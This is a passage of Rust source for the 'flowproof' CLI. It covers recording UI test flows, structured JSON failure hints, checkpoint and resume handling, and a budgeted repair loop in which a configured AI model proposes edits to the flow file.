        #[cfg(not(windows))]
        return Err(
            "app 'vision' captures and injects input natively, which exists only on Windows \
             today"
                .into(),
        );
    }
    if app == "windows" {
        #[cfg(windows)]
        {
            let driver = UiaAppDriver::new().map_err(|e| e.to_string())?;
            return Ok(Box::new(driver));
        }
        #[cfg(not(windows))]
        return Err(
            "app: {command, window_title} drives a Windows program through UI Automation, \
             which exists only on Windows"
                .into(),
        );
    }
    if app == "api" {
        // No UI: out-of-band assertions run without a driver. Works on
        // every platform.
        return Ok(Box::new(flowproof_driver::NoOpDriver::new()));
    }
    let driver = UiaAppDriver::new().map_err(|e| e.to_string())?;
    Ok(Box::new(driver))
}

/// JSON rendering of a record failure for `--json` callers: always one
/// object, so a caller never has to scrape stderr for the reason. `error` is
/// the one-line message; `failure` names the step, the kind of failure, what
/// the app was showing and what to try. A clarification also keeps its
/// structured payload, which the driving agent acts on.
fn record_failure_json(err: &flowproof_agent::LocatedRecordError) -> serde_json::Value {
    let message = err.error.to_string();
    let kind = failure_kind(err.error.kind(), err.at.screen.as_ref());
    let mut failure = serde_json::json!({
        "kind": kind,
        "message": message,
        "hint": failure_hint(kind, err.at.screen.as_ref()),
    });
    if let Some(step) = &err.at.step {
        failure["step"] = serde_json::json!(step);
    }
    if let Some(screen) = &err.at.screen {
        failure["screen"] = serde_json::json!(screen);
    }
    let mut payload = serde_json::json!({ "error": message, "failure": failure });
    if let flowproof_agent::RecordError::NeedsClarification(c) = &err.error {
        payload["needs_clarification"] = serde_json::json!(c);
    }
    payload
}

/// The same shape for a failure before recording could start (the flow
/// does not load, the driver cannot be built): no step, no screen. A missing
/// browser is its own kind, because the fix is on the machine, not the flow.
fn setup_failure_json(message: &str) -> serde_json::Value {
    let kind = if message.contains(flowproof_adapters::NO_BROWSER) {
        "no_browser"
    } else {
        "flow_setup"
    };
    serde_json::json!({
        "error": message,
        "failure": {
            "kind": kind,
            "message": message,
            "hint": failure_hint(kind, None),
        },
    })
}

/// When the app's own message line shows an error, that message is the
/// reason: whatever the step then failed to find or read followed from it.
fn failure_kind(
    kind: &'static str,
    screen: Option<&flowproof_driver::FailureScreen>,
) -> &'static str {
    let app_refused = screen
        .and_then(|s| s.status.as_ref())
        .is_some_and(|status| matches!(status.severity.as_str(), "error" | "abort"));
    match kind {
        "app_error" | "element_not_found" | "assertion_failed" | "page_not_ready"
            if app_refused =>
        {
            "rejected_by_app"
        }
        other => other,
    }
}

/// What a person can do about a failure of `kind`, in their words.
fn failure_hint(kind: &str, screen: Option<&flowproof_driver::FailureScreen>) -> String {
    let popup = screen.and_then(|s| s.popup.as_ref());
    let answer_popup = |title: &str| {
        format!(
            "A window{} is open over the screen. Add a step that answers it before this one, \
             or record again once it no longer appears.",
            if title.is_empty() {
                String::new()
            } else {
                format!(" \"{title}\"")
            }
        )
    };
    match kind {
        "rejected_by_app" => {
            let said = screen
                .and_then(|s| s.status.as_ref())
                .map(|status| format!("The app said \"{}\". ", status.text))
                .unwrap_or_default();
            format!(
                "{said}Check the values this step enters (the flow's test data or the \
                 environment's values) and that the user is allowed to do this."
            )
        }
        "element_not_found" => match (popup, screen.and_then(|s| s.title.as_deref())) {
            (Some(popup), _) => answer_popup(&popup.title),
            (None, Some(title)) => format!(
                "The field or button is not on \"{title}\"{}. The flow probably reached a \
                 different screen than when it was written: check the step before this one.",
                screen
                    .and_then(|s| s.transaction.as_deref())
                    .map(|t| format!(" ({t})"))
                    .unwrap_or_default()
            ),
            (None, None) => "The field or button is not on the screen. Check that the step \
                             before this one reached the screen this step expects."
                .into(),
        },
        "app_error" => match popup {
            Some(popup) => answer_popup(&popup.title),
            None => "The app or its driver reported the error above. Check the app is open, \
                     logged in and on the screen this step expects."
                .into(),
        },
        "assertion_failed" => "The screen does not show what this step expects. If the app \
                               changed on purpose, update the expected value; otherwise check \
                               the step before this one."
            .into(),
        "unexpected_dialog" => "A dialog opened that the flow does not expect. Add a step that \
                                answers it before this one."
            .into(),
        "needs_clarification" => "Reword the step so it names one thing on the screen: the \
                                  field's label or the button's caption."
            .into(),
        "page_not_ready" => "The screen still shows a problem from the previous step, quoted \
                             above. Check that step did everything it should; if the screen was \
                             still loading, add a step that waits for what it should show."
            .into(),
        "authoring" => "flowproof could not turn this step into an action. Name the field or \
                        button exactly as the screen shows it, or configure an authoring model \
                        with `flowproof config ai`."
            .into(),
        "model_auth" => "The model provider refused the API key: it may have expired, been \
                         revoked, or not be allowed to use this model. Set a working key with \
                         `flowproof config ai`, then record again."
            .into(),
        "missing_value" => "A value the flow uses is not set, or is empty where a check needs \
                            text. Set it in the environment or the flow's values, then record \
                            again."
            .into(),
        "secret_leak" => "A secret value showed up where the flow asserts it must not. That is \
                          a finding about the app, not a problem with the flow."
            .into(),
        "flow_setup" => "The flow cannot record as written. Fix what the message names, then \
                         record again."
            .into(),
        "no_browser" => "Web flows need Google Chrome, Microsoft Edge, Chromium or Brave on \
                         this machine. Install one, or set CHROME to the path of one, then \
                         record again."
            .into(),
        _ => "flowproof could not finish the recording. Check the disk has space and the \
              folder is writable, then record again."
            .into(),
    }
}

struct RecordOptions {
    out: Option<PathBuf>,
    values: ValuesArgs,
    json: bool,
    author: AuthorArg,
    reuse: bool,
    resume: bool,
    note: Option<String>,
    verify: bool,
    recording: flowproof_driver::RecordingOptions,
    no_repair: bool,
    repair_attempts: Option<u8>,
    agent_conversation: bool,
    invent_data: bool,
}

/// Puts back the data policy that was in force before a recording set its
/// own, when the recording ends.
struct DataPolicyGuard(Option<flowproof_agent::author::DataPolicy>);

impl DataPolicyGuard {
    /// The policy of one `record`: the names of the values supplied for the
    /// flow, and whether the person agreed to made-up data.
    fn set(variables: Vec<String>, invent: bool) -> Self {
        Self(Some(flowproof_agent::author::set_data_policy(
            flowproof_agent::author::DataPolicy { variables, invent },
        )))
    }
}

impl Drop for DataPolicyGuard {
    fn drop(&mut self) {
        if let Some(previous) = self.0.take() {
            flowproof_agent::author::set_data_policy(previous);
        }
    }
}

/// Whether a recording stopped because a step needs data nothing supplies
/// and the person has not agreed to made-up data. Repair must not touch
/// that: a model asked to fix the step would write values of its own into
/// the flow file, which is the made-up data the person was not asked about.
fn stopped_for_missing_data(err: &flowproof_agent::LocatedRecordError) -> bool {
    let marker = flowproof_agent::author::INVENT_CONSENT_MARKER;
    match &err.error {
        flowproof_agent::RecordError::NeedsClarification(c) => c.reason.contains(marker),
        other => other.to_string().contains(marker),
    }
}

/// Load a flow spec and apply the same suite/values/identity context
/// `record` always applies. Factored out so the repair loop (which reloads
/// the spec after patching the `.flow.yaml` on disk) stays in lockstep with
/// the initial load instead of drifting.
///
/// Returns the [`EnvOverlay`] guard alongside the spec: it restores the
/// environment on drop, so the caller MUST keep it alive for as long as the
/// spec's `${VAR}`s need to resolve (i.e. through the `record` call itself),
/// not just through this function.
fn load_prepared_spec(
    spec_path: &Path,
    values: &ValuesArgs,
) -> Result<(FlowSpec, EnvOverlay), String> {
    let mut spec = FlowSpec::load(spec_path).map_err(|e| e.to_string())?;
    let manifest = apply_suite_context(spec_path)?;
    let overlay = apply_values_context(spec_path, values)?;
    if spec.browser.is_none() {
        spec.browser = manifest.as_ref().and_then(|m| m.browser.clone());
    }
    dereference_identity(&mut spec, manifest.as_ref())?;
    Ok((spec, overlay))
}

/// Opt-in desktop progress stays on stderr so stdout remains one JSON result.
fn recording_progress(message: &str) {
    if std::env::var("FLOWPROOF_PROGRESS").as_deref() == Ok("1") {
        eprintln!("[PROGRESS] {message}");
    }
}

fn cmd_record(spec_path: &Path, options: RecordOptions) -> Result<u8, String> {
    let RecordOptions {
        out,
        values,
        json,
        author,
        reuse,
        resume,
        note,
        verify,
        recording,
        no_repair,
        repair_attempts,
        agent_conversation,
        invent_data,
    } = options;
    // One budget, shared by both repair loops below.
    let mut budget = RepairBudget::new(repair_attempts);
    let (spec, env_overlay) = match load_prepared_spec(spec_path, &values) {
        Ok(prepared) => prepared,
        Err(message) => return setup_failure_result(message, json),
    };
    // The model hears which values were supplied, by name, and makes none up
    // unless the person said it may.
    let _data_policy = DataPolicyGuard::set(env_overlay.names(), invent_data);
    let _env_overlay = env_overlay;
    if let Err(message) = guard_launch_exec(&spec) {
        return setup_failure_result(message, json);
    }
    if let Some(reason) = spec.skip_reason() {
        if json {
            println!("{}", serde_json::json!({ "skipped": reason }));
        } else {
            println!("[SKIP] {} ({reason})", spec.name);
        }
        return Ok(EXIT_PASS);
    }
    let out = out.unwrap_or_else(|| default_trace_path(spec_path));

    if author == AuthorArg::Auto
        && spec.has_plain_steps()
        && matches!(
            flowproof_agent::ConfiguredModel::from_env_result(),
            Ok(None)
        )
    {
        eprintln!(
            "WARNING: no authoring model is configured; plain steps will try deterministic grammar fallback"
        );
    }

    if agent_conversation {
        if spec.app.id() != "agent" {
            return Err("--agent-conversation is only for app: agent flows".to_string());
        }
        let stdin = std::io::stdin();
        let mut input = stdin.lock();
        let mut output = std::io::stdout();
        let deliveries =
            agent_flow::record_interactive(&spec, spec_path, &out, &mut input, &mut output)?;
        if json {
            println!(
                "{}",
                serde_json::json!({ "recorded": out, "app": "agent", "deliveries": deliveries })
            );
        }
        return Ok(EXIT_PASS);
    }

    // An agent flow does not use the record/replay driver at all: its
    // trace is a cassette recorded at the model boundary.
    if spec.app.id() == "agent" {
        // The containment tier prints on EVERY agent run, on every platform,
        // pass or fail - computed before the run so it shows even when
        // recording errors out.
        let predicted = agent_flow::containment(&spec);
        if !json {
            println!("{}", predicted.report_line());
        }
        let (tier, outcome) = agent_flow::record(&spec, &out);
        // Reprinted only when the RUN decided a different tier than the probe
        // predicted. On Linux they agree by construction, so this is silent;
        // on Windows the run is the authority and the line above was a guess.
        if !json && tier != predicted {
            println!("{}", tier.report_line());
        }
        outcome?;
        if json {
            println!(
                "{}",
                serde_json::json!({
                    "recorded": out,
                    "app": "agent",
                    "containment": tier.report_line(),
                    "contained": tier.is_enforced(),
                })
            );
        } else {
            println!("Recorded '{}' -> {}", spec.name, out.display());
        }
        return Ok(EXIT_PASS);
    }

    // What the last recording left about the step it stopped at. A note
    // without one has no step to go to, so it is refused rather than dropped.
    let earlier = if resume { stuck_step(&out) } else { None };
    if note.is_some() && earlier.is_none() {
        return setup_failure_result(
            "--note is for a recording that stopped at a step: nothing is remembered about \
             one for this flow. Record with --resume first, then pass the note"
                .to_string(),
            json,
        );
    }
    let guidance = earlier
        .as_ref()
        .map(|stuck| stuck.guidance(note.as_deref()));
    let remember = |err: &flowproof_agent::LocatedRecordError,
                    report: Option<&flowproof_agent::RepairReport>| {
        stuck_after(earlier.as_ref(), note.as_deref(), err, report)
    };

    // The report beside the flow is about its latest recording. An older
    // one would outlive a recording that needed no repair, and it can quote
    // the application's screen.
    discard_repair_report(&out);
    recording_progress("Preparing recording");
    let mut driver = match record_driver(&spec) {
        Ok(driver) => driver,
        Err(message) => return setup_failure_result(message, json),
    };
    // --reuse: consult the existing trace per step, re-authoring only
    // drift; the old steps come from the trace being replaced.
    let (old_steps, resumed_from) = if reuse {
        let (_, steps) = flowproof_replay::load_trace(&out)
            .map_err(|e| format!("--reuse needs an existing trace at {}: {e}", out.display()))?;
        (Some(steps), None)
    } else if resume {
        match resume_steps(&out) {
            Some((steps, from)) => {
                recording_progress(&format!(
                    "Resuming from the {from}: replaying up to {} recorded step{} first",
                    steps.len(),
                    if steps.len() == 1 { "" } else { "s" }
                ));
                (Some(steps), Some(from))
            }
            None => (None, None),
        }
    } else {
        (None, None)
    };
    recording_progress("Recording steps");
    let result = flowproof_agent::record_located_guided(
        &spec,
        &mut driver,
        &out,
        author.into(),
        old_steps.as_deref(),
        recording,
        guidance.as_ref(),
    );
    let summary = match result {
        Ok(summary) => summary,
        Err(err) => {
            // `--reuse` re-records against an existing trace's steps; the
            // repair loop rewrites the spec file itself, which would desync
            // that reuse cursor, so repair does not engage on top of it.
            // `--resume` does: each repair rerun replays the steps this
            // attempt got through, not the cursor it started from.
            if !no_repair && !reuse && !stopped_for_missing_data(&err) {
                recording_progress("Checking recording failure");
                match run_repair_loop(
                    spec_path,
                    &values,
                    &out,
                    author,
                    recording,
                    err,
                    &mut budget,
                    guidance.as_ref(),
                ) {
                    RepairLoopOutcome::Passed { summary, report } => {
                        write_repair_report(&out, &report)?;
                        if !json {
                            print_repair_report(&report);
                        }
                        summary
                    }
                    RepairLoopOutcome::NotRepaired(err) => {
                        keep_checkpoint(&out, &spec, &err, remember(&err, None));
                        return record_failure_result(&err, json);
                    }
                    RepairLoopOutcome::GaveUp(err, report) => {
                        write_repair_report(&out, &report)?;
                        keep_checkpoint(&out, &spec, &err, remember(&err, Some(&report)));
                        return emit_repair_failure(&err, &report, json);
                    }
                }
            } else {
                keep_checkpoint(&out, &spec, &err, remember(&err, None));
                return record_failure_result(&err, json);
            }
        }
    };
    // A finished recording supersedes whatever an earlier one stopped at.
    discard_checkpoint(&out);
    if json {
        let mut payload = serde_json::json!({
            "trace_path": summary.trace_path,
            "steps": summary.steps,
            "reused_steps": summary.reused_steps,
            "routing": summary.routing,
        });
        if let Some(from) = resumed_from {
            payload["resumed_from"] = from.into();
        }
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).map_err(|e| e.to_string())?
        );
    } else {
        for decision in &summary.routing {
            println!(
                "  [AUTHOR {}] {}: {}",
                decision.route, decision.step, decision.intent
            );
            if let Some(warning) = &decision.warning {
                eprintln!("WARNING: step {}: {warning}", decision.step);
            }
        }
        let reused = if summary.reused_steps > 0 {
            format!(" ({} reused)", summary.reused_steps)
        } else {
            String::new()
        };
        println!(
            "Recorded '{}': {} steps{reused} -> {}",
            spec.name,
            summary.steps,
            summary.trace_path.display()
        );
    }
    if verify {
        return verify_recording(spec_path, &summary.trace_path, values, json, recording);
    }
    Ok(EXIT_PASS)
}

/// Emit a `record` failure the way this CLI always has, when the repair
/// loop did not run at all (no model configured, or `--reuse`/`--no-repair`).
fn record_failure_result(
    err: &flowproof_agent::LocatedRecordError,
    json: bool,
) -> Result<u8, String> {
    // The failure is data, not just a message: with --json it goes to stdout
    // so a caller can show the step, the app's own message and a next step.
    // stderr keeps the line it always had.
    if json {
        println!(
            "{}",
            serde_json::to_string_pretty(&record_failure_json(err)).map_err(|e| e.to_string())?
        );
        eprintln!("error: {}", err.error);
        return Ok(EXIT_ERROR);
    }
    Err(err.error.to_string())
}

/// [`record_failure_result`] for a failure before recording could start.
fn setup_failure_result(message: String, json: bool) -> Result<u8, String> {
    if json {
        println!(
            "{}",
            serde_json::to_string_pretty(&setup_failure_json(&message))
                .map_err(|e| e.to_string())?
        );
        eprintln!("error: {message}");
        return Ok(EXIT_ERROR);
    }
    Err(message)
}

/// Report a final repair failure: the `--json` output carries the loop's
/// report as its `repair` field; without `--json` it is printed.
fn emit_repair_failure(
    err: &flowproof_agent::LocatedRecordError,
    report: &flowproof_agent::RepairReport,
    json: bool,
) -> Result<u8, String> {
    if json {
        let mut payload = record_failure_json(err);
        payload["repair"] = serde_json::to_value(report).map_err(|e| e.to_string())?;
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).map_err(|e| e.to_string())?
        );
        eprintln!("error: {}", err.error);
        return Ok(EXIT_ERROR);
    }
    print_repair_report(report);
    Err(err.error.to_string())
}

enum RepairLoopOutcome {
    Passed {
        summary: flowproof_agent::RecordSummary,
        report: flowproof_agent::RepairReport,
    },
    /// Repair never engaged: no authoring model is configured. The original
    /// failure is reported exactly as it would be without plan 007.
    NotRepaired(flowproof_agent::LocatedRecordError),
    GaveUp(
        flowproof_agent::LocatedRecordError,
        flowproof_agent::RepairReport,
    ),
}

/// How many times one recording may ask the model for a fix, and how many
/// it has used. `--repair-attempts` sets the limit; unset, it is
/// [`flowproof_agent::RepairOptions`]'s default.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct RepairBudget {
    max_attempts: usize,
    used: usize,
}

impl RepairBudget {
    fn new(repair_attempts: Option<u8>) -> Self {
        Self {
            max_attempts: repair_attempts.map_or_else(
                || flowproof_agent::RepairOptions::default().max_attempts,
                usize::from,
            ),
            used: 0,
        }
    }
}

/// One line of an attempt in the desktop's live log, beside the `[PROGRESS]`
/// stage lines and on the same opt-in. Every line of an attempt carries its
/// number - `[RETRY] 2 of 5 · …` - so asking the model, its answer and the
/// run that follows read as one retry. One line each, whatever the model
/// wrote.
fn retry_line(attempt: usize, max: usize, message: &str) {
    if std::env::var("FLOWPROOF_PROGRESS").as_deref() == Ok("1") {
        let message = message.split_whitespace().collect::<Vec<_>>().join(" ");
        eprintln!("[RETRY] {attempt} of {max} · {message}");
    }
}

/// `text` without its closing full stop, so a model's sentence can be
/// followed by one of ours without doubling it.
fn without_full_stop(text: &str) -> &str {
    text.trim_end().trim_end_matches('.')
}

/// What the loop runs after a failure, from the model's answer.
#[derive(Debug, PartialEq)]
enum NextRun {
    /// The model's change applies: run the changed flow, replaying the steps
    /// that already passed.
    Changed { yaml: String, rationale: String },
    /// Nothing changed: run the flow again as it is, from the start. `note`
    /// says why, in the words the log and the report show.
    Again { note: String },
}

/// Decide the next run from the model's answer to a failure at
/// `failing_intent`. It never ends repair: the model saying a failure cannot
/// be fixed is a judgment on one look at the app, not proof, so the flow is
/// run again and the model asked again until the attempts run out. `tried`
/// holds every version of the flow file this loop has run; a change back to
/// one of them is not run as a change.
fn next_run(
    raw: &str,
    failing_intent: &str,
    answer: Result<flowproof_agent::ProposedPatch, String>,
    tried: &[serde_yaml::Value],
) -> NextRun {
    let again = |note: String| NextRun::Again { note };
    let patch = match answer {
        Ok(patch) => patch,
        Err(e) => return again(format!("AI could not be asked for a fix: {e}")),
    };
    if let Some(reason) = &patch.engine_gap {
        return again(format!("AI says this can't be fixed in the flow: {reason}"));
    }
    let Some(path) = flowproof_agent::find_step_path(raw, failing_intent) else {
        return again(format!(
            "AI's change has no step to go to: no step in the flow matches '{failing_intent}'"
        ));
    };
    let applied = match (&patch.step_yaml, patch.widen_timeout_seconds) {
        (_, Some(seconds)) => flowproof_agent::widen_timeout(raw, &path, seconds),
        (Some(step_yaml), None) => flowproof_agent::apply_patch(raw, &path, step_yaml),
        (None, None) => return again("AI proposed no change".to_string()),
    };
    let yaml = match applied {
        Ok(yaml) => yaml,
        Err(e) => return again(format!("AI's change was refused: {e}")),
    };
    if serde_yaml::from_str::<serde_yaml::Value>(&yaml).is_ok_and(|v| tried.contains(&v)) {
        return again("AI proposed a change it had already tried".to_string());
    }
    NextRun::Changed {
        yaml,
        rationale: patch.rationale,
    }
}

/// Plan 007's autonomous repair loop: on a `record` failure, ask the
/// configured authoring model for a minimal `.flow.yaml` edit, apply it
/// directly (no approval prompt — see the plan's "what's different from
/// proposing-and-approving"), and run again. Every attempt is one run, until
/// one passes or `budget.max_attempts` is spent: when the model's answer
/// changes nothing (it calls the failure unfixable, repeats a change, or
/// proposes one the engine refuses) the flow is run again unchanged from the
/// start, and the model hears that on the next attempt. Only a problem no run
/// can change ends it sooner: a setup error, or a flow file that cannot be
/// read, written or loaded.
///
/// `guidance` is what an earlier recording left about the step it stopped
/// at: the model hears those attempts as ones that did not help, is given
/// the person's note when the failure is at that step, and every run of the
/// loop authors that step with both.
#[allow(clippy::too_many_arguments)] // one call site; a struct would only rename the list
fn run_repair_loop(
    spec_path: &Path,
    values: &ValuesArgs,
    out: &Path,
    author: AuthorArg,
    recording: flowproof_driver::RecordingOptions,
    first_err: flowproof_agent::LocatedRecordError,
    budget: &mut RepairBudget,
    guidance: Option<&flowproof_agent::StepGuidance>,
) -> RepairLoopOutcome {
    if first_err.error.is_setup_error() {
        return RepairLoopOutcome::NotRepaired(first_err);
    }
    let Some(mut client) = flowproof_agent::ConfiguredModel::from_env() else {
        return RepairLoopOutcome::NotRepaired(first_err);
    };
    let mut attempts = Vec::new();
    let mut err = first_err;
    // A failure at the step the last recording stopped at starts from what
    // was already tried there, so the model does not propose it again.
    let first_intent = flowproof_agent::diagnose(&err.error).failing_intent;
    let mut previous_rationales: Vec<String> = guidance
        .filter(|g| first_intent.as_deref() == Some(g.intent.as_str()))
        .map(|g| g.earlier.clone())
        .unwrap_or_default();
    // Every version of the flow file this loop has run, parsed so a change
    // that only reformats the file still counts as the same version.
    let mut tried: Vec<serde_yaml::Value> = Vec::new();
    let max = budget.max_attempts;
    let stop = |err, attempts, outcome| {
        RepairLoopOutcome::GaveUp(err, flowproof_agent::RepairReport { attempts, outcome })
    };

    for attempt in (budget.used + 1)..=max {
        // A run that stopped for data nothing supplies is the person's to
        // answer, whichever run of the loop it was.
        if stopped_for_missing_data(&err) {
            let last_error = err.error.to_string();
            return stop(
                err,
                attempts,
                flowproof_agent::RepairOutcome::BudgetExhausted { last_error },
            );
        }
        budget.used = attempt;
        let ctx = flowproof_agent::diagnose(&err.error);
        let raw = match std::fs::read_to_string(spec_path) {
            Ok(raw) => raw,
            Err(e) => {
                let last_error = format!("cannot read {}: {e}", spec_path.display());
                return stop(
                    err,
                    attempts,
                    flowproof_agent::RepairOutcome::BudgetExhausted { last_error },
                );
            }
        };
        if let Ok(version) = serde_yaml::from_str::<serde_yaml::Value>(&raw) {
            if !tried.contains(&version) {
                tried.push(version);
            }
        }

        let next = match &ctx.failing_intent {
            None => NextRun::Again {
                note: "This failure isn't tied to one step, so there is nothing for AI to change"
                    .to_string(),
            },
            Some(failing_intent) => {
                // What the model is told already ran. Without it, a failed
                // assert or a missing element read as a flow that never got
                // going, and the model declined to patch the step on that basis.
                let completed_steps = match &err.error {
                    flowproof_agent::RecordError::NeedsClarification(c) => {
                        c.completed_steps.clone()
                    }
                    _ => passed_intents(&err.completed),
                };
                retry_line(attempt, max, "Asking AI for a fix");
                let mut guided = flowproof_agent::Guided::new(
                    &mut client,
                    guidance.and_then(|g| g.for_repair(failing_intent)),
                );
                let answer = flowproof_agent::propose_patch(
                    &mut guided,
                    &raw,
                    &ctx,
                    &completed_steps,
                    attempt,
                    &previous_rationales,
                )
                .map_err(|e| e.to_string());
                next_run(&raw, failing_intent, answer, &tried)
            }
        };

        // The steps before the failure already worked: a changed flow replays
        // them from the failed attempt instead of asking the model to author
        // them again. Each is still checked against the live app, and one
        // whose target has gone is authored fresh, exactly as `record
        // --reuse` does. An unchanged flow starts over, in a new session, so
        // a failure that only happens sometimes gets a clean second look.
        let passed = match &next {
            NextRun::Changed { yaml, rationale } => {
                if let Err(e) = std::fs::write(spec_path, yaml) {
                    let last_error = format!("cannot write {}: {e}", spec_path.display());
                    return stop(
                        err,
                        attempts,
                        flowproof_agent::RepairOutcome::BudgetExhausted { last_error },
                    );
                }
                previous_rationales.push(rationale.clone());
                attempts.push(flowproof_agent::RepairAttempt {
                    attempt,
                    category: ctx.category.to_string(),
                    failing_intent: ctx.failing_intent.clone(),
                    error_detail: ctx.detail.clone(),
                    rationale: Some(rationale.clone()),
                    applied: true,
                });
                let passed = (!err.completed.is_empty()).then(|| err.completed.clone());
                let replaying = match &passed {
                    Some(steps) => format!(
                        ", replaying {} recorded step{} first",
                        steps.len(),
                        if steps.len() == 1 { "" } else { "s" }
                    ),
                    None => String::new(),
                };
                retry_line(
                    attempt,
                    max,
                    &format!(
                        "AI changed \"{}\": {}. Running the changed flow{replaying}",
                        ctx.failing_intent.as_deref().unwrap_or_default(),
                        without_full_stop(rationale)
                    ),
                );
                passed
            }
            NextRun::Again { note } => {
                previous_rationales.push(format!(
                    "{note} (nothing was changed; the flow was run again as it was)"
                ));
                attempts.push(flowproof_agent::RepairAttempt {
                    attempt,
                    category: ctx.category.to_string(),
                    failing_intent: ctx.failing_intent.clone(),
                    error_detail: ctx.detail.clone(),
                    rationale: Some(note.clone()),
                    applied: false,
                });
                retry_line(
                    attempt,
                    max,
                    &format!(
                        "{}. Running the flow again from the start; it may fail the same way",
                        without_full_stop(note)
                    ),
                );
                None
            }
        };

        let (rerun_spec, _rerun_env_overlay) = match load_prepared_spec(spec_path, values) {
            Ok(result) => result,
            Err(last_error) => {
                return stop(
                    err,
                    attempts,
                    flowproof_agent::RepairOutcome::BudgetExhausted { last_error },
                )
            }
        };
        let mut driver = match record_driver(&rerun_spec) {
            Ok(driver) => driver,
            Err(last_error) => {
                return stop(
                    err,
                    attempts,
                    flowproof_agent::RepairOutcome::BudgetExhausted { last_error },
                )
            }
        };
        match flowproof_agent::record_located_guided(
            &rerun_spec,
            &mut driver,
            out,
            author.into(),
            passed.as_deref(),
            recording,
            guidance,
        ) {
            Ok(summary) => {
                return RepairLoopOutcome::Passed {
                    summary,
                    report: flowproof_agent::RepairReport {
                        attempts,
                        outcome: flowproof_agent::RepairOutcome::Passed,
                    },
                }
            }
            // A run can stop on something no further run changes - a
            // variable with no value, a key the provider refuses.
            Err(new_err) if new_err.error.is_setup_error() => {
                let reason = new_err.error.to_string();
                return stop(
                    new_err,
                    attempts,
                    flowproof_agent::RepairOutcome::NotApplicable { reason },
                );
            }
            Err(new_err) => err = new_err,
        }
    }

    let last_error = err.error.to_string();
    stop(
        err,
        attempts,
        flowproof_agent::RepairOutcome::BudgetExhausted { last_error },
    )
}

/// The flow steps behind a failure's passed trace steps, in order. One flow
/// step can mint several trace steps, all carrying its intent, so a run of
/// equal intents is one step - which also folds two identical steps in a
/// row into one, a loss the prompt can bear.
fn passed_intents(steps: &[flowproof_trace::Step]) -> Vec<String> {
    let mut intents: Vec<String> = Vec::new();
    for step in steps {
        if intents.last() != Some(&step.intent) {
            intents.push(step.intent.clone());
        }
    }
    intents
}

/// Sibling report path for a trace, e.g. `flow.trace.jsonl` ->
/// `flow.repair.json`. `Path::with_extension` only strips the last
/// component of a `.trace.jsonl`-style compound suffix, which would give
/// `flow.trace.repair.json` — strip both known suffixes first.
fn repair_report_path(out: &Path) -> PathBuf {
    let name = out
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("flow.trace.jsonl");
    let stem = name
        .strip_suffix(".trace.jsonl")
        .or_else(|| name.strip_suffix(".jsonl"))
        .unwrap_or(name);
    out.with_file_name(format!("{stem}.repair.json"))
}

/// Sibling checkpoint path for a trace, e.g. `flow.trace.jsonl` ->
/// `flow.checkpoint.json`: where a failed recording leaves the steps it got
/// through for `record --resume`.
fn checkpoint_path(out: &Path) -> PathBuf {
    let name = out
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("flow.trace.jsonl");
    let stem = name
        .strip_suffix(".trace.jsonl")
        .or_else(|| name.strip_suffix(".jsonl"))
        .unwrap_or(name);
    out.with_file_name(format!("{stem}.checkpoint.json"))
}

/// What a failed recording got through. Deliberately not a trace: it has no
/// header and nothing loads it as one, so a half recording cannot be replayed
/// as if it were the flow.
#[derive(Debug, serde::Serialize, serde::Deserialize)]
struct Checkpoint {
    /// The flow step the recording failed on, 1-based, as the live progress
    /// line numbered it.
    failed_at: Option<usize>,
    steps: Vec<flowproof_trace::Step>,
    /// What is remembered about the step the recording stopped at. Absent
    /// in a checkpoint written before this existed, and when the failure was
    /// not at a step.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    stuck: Option<Stuck>,
}

/// The step a recording stopped at and what has been tried and said about
/// it since, across every recording that stopped there: the next `record
/// --resume` hands it to the model, so that step is not worked on as if
/// nobody had seen it before.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
struct Stuck {
    /// The step's wording in the flow file.
    intent: String,
    /// Oldest first.
    history: Vec<Turn>,
}

#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
struct Turn {
    kind: TurnKind,
    text: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "lowercase")]
enum TurnKind {
    /// How a recording stopped at the step. One per recording that stopped
    /// there; the latest is the failure that recording reported.
    Stopped,
    /// What repair answered, and what running the flow again came to.
    Tried,
    /// A `--note` from the person recording.
    Said,
}

/// The most turns a checkpoint keeps for one step; the latest are kept.
const MAX_TURNS: usize = 24;
/// The most characters of one turn: an error can quote a whole screen.
const MAX_TURN_CHARS: usize = 600;
/// The most characters `--note` takes.
const MAX_NOTE_CHARS: usize = 2000;

/// `--note`: trimmed, not empty, and short enough to be a note.
fn note_arg(raw: &str) -> Result<String, String> {
    let note = raw.trim();
    if note.is_empty() {
        return Err("the note is empty".to_string());
    }
    if note.chars().count() > MAX_NOTE_CHARS {
        return Err(format!(
            "the note is longer than {MAX_NOTE_CHARS} characters"
        ));
    }
    Ok(note.to_string())
}

impl Turn {
    /// One line, bounded, so neither the checkpoint nor a prompt built from
    /// it grows with what an error happened to quote.
    fn new(kind: TurnKind, text: &str) -> Self {
        let line = text.split_whitespace().collect::<Vec<_>>().join(" ");
        let text = if line.chars().count() > MAX_TURN_CHARS {
            let cut: String = line.chars().take(MAX_TURN_CHARS).collect();
            format!("{cut}…")
        } else {
            line
        };
        Self { kind, text }
    }
}

impl Stuck {
    /// What the model is given when this step is authored again, with the
    /// note the person passed to this run, if any.
    fn guidance(&self, note: Option<&str>) -> flowproof_agent::StepGuidance {
        flowproof_agent::StepGuidance {
            intent: self.intent.clone(),
            earlier: self
                .history
                .iter()
                .map(|turn| match turn.kind {
                    TurnKind::Stopped | TurnKind::Tried => turn.text.clone(),
                    TurnKind::Said => format!("The person recording said: \"{}\"", turn.text),
                })
                .collect(),
            note: note.map(str::to_string),
        }
    }
}

/// What to remember about the step a recording just stopped at. History
/// carries over only while it is the same step: `earlier` and the `note`
/// given to this run are about that step and no other. `report` is the
/// repair loop's, when it ran. `None` when the failure is not at a step.
fn stuck_after(
    earlier: Option<&Stuck>,
    note: Option<&str>,
    err: &flowproof_agent::LocatedRecordError,
    report: Option<&flowproof_agent::RepairReport>,
) -> Option<Stuck> {
    let intent = err.at.step.as_ref()?.intent.clone();
    let mut history = match earlier {
        Some(stuck) if stuck.intent == intent => {
